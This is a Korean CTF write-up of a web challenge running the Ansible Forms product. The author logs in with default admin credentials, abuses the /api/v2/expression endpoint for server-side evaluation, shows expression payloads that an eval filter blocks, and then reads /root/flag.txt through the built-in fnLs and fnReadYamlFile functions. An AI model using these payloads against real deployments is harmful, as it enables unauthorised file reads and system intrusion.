# BYPASS CTF 2026-27 Quals - [Web] Internal Ops Panel

| 분야 | 점수 | 풀이 |
|---|---|---|
| Web | 250 | 2026-12-26 18:53 KST |

### Description

> A small internal tool some ops teams use to trigger automated jobs from a web form, instead of SSHing in by hand.
>
> Find out what it trusts that it really shouldn't.

<br>

### Analysis

접속해보니 title에 `Ansible Forms` 문구가 보인다.

JS에서 API 경로를 뽑아 `/api/v2/version`을 확인해보니 6.2.0 버전이다.

```text
{"version":"6.2.0","server":{"gitSha":"unknown","dirty":false,"buildTime":"unknown"}}
```

제품의 기본 관리자 계정 `admin / <password>`를 한번 넣어보았다.

그대로 로그인이 되고 admin 토큰을 받을수 있었다.

```bash
B=http://<server>:20113
curl -si -m 15 -X POST -u 'admin:<password>' $B/api/v2/auth/login
```

```text
HTTP/1.1 200 OK
# ...
{"token":"<token>","refreshtoken":"<token>"}
```

JS를 보면 폼 필드의 식을 `/api/v2/expression`으로 보낸다.

```js
const e={expression:o.value};
// ...
(await axios.post(`/api/v2/expression?noLog=${!!a.noLog}`,e,TokenStorage.getAuthentication())).data
```

같은 요청을 직접 보내는 `expr.sh`를 만들었다. `$D`는 작업 폴더이고 `token.txt`에는 받은 토큰이 들어있다.

```bash
echo "== expr $1"
curl -s -m 8 -w '\n[%{http_code} %{time_total}s]\n' -H "Authorization: Bearer $(cat $D/work/token.txt)" -H 'Content-Type: application/json' --data-binary "$(py -c 'import json,sys;print(json.dumps({"expression":sys.argv[1]}))' "$1")" "http://<server>:20113/api/v2/expression?noLog=false" | head -c 6000
```

`1+1`을 보내니 `2`가 돌아온다. 서버가 식을 평가하고있다.

<br>

### 삽질

`process` 객체가 보여서 환경변수와 `fs` 모듈로 바로 읽으려했으나 `Abuse attempt of eval function` 필터링에 막혔다.

```js
Object.keys(fn).join(",")
Object.entries(process.env).filter(e=>/flag|ctf|bypass/i.test(e.join("="))).concat([[process.version, typeof process.getBuiltinModule, process.cwd()]])
["/","/app","/root","/tmp","/tmp/myplaybooks","/home","/opt"].map(d=>{try{return d+": "+process.getBuiltinModule("fs").readdirSync(d).join(" ")}catch(e){return d+": "+e.message}})
```

돌아온 응답은 차례로 다음과 같다. 셋 다 500이다.

```text
{"error":"Error: Abuse attempt of eval function, using custom functions, try runLocal"}
{"error":"Error: Abuse attempt of eval function, attempt to get environment variables"}
{"error":"Error: Abuse attempt of eval function, using custom functions, try runLocal"}
```

<br>

### Exploit

필터링은 제품의 내장함수 `fn.fnLs`, `fn.fnReadYamlFile`은 막지 않는다.

`/root`를 확인해보니 `flag.txt`가 있다.

```bash
bash work/expr.sh "fn.fnLs('/')"
bash work/expr.sh "fn.fnLs('/root')"
```

![/root에 flag.txt가 보인다](img/07.png)

경로도 막지 않아 `/root/flag.txt`를 그대로 읽어보았다.

```bash
bash work/expr.sh "fn.fnReadYamlFile('/root/flag.txt')"
```

![flag.txt를 읽은 응답](img/08.png)

flag is

***BYPASS{07b231993d3678e6f2b0b6efa8320f45}***
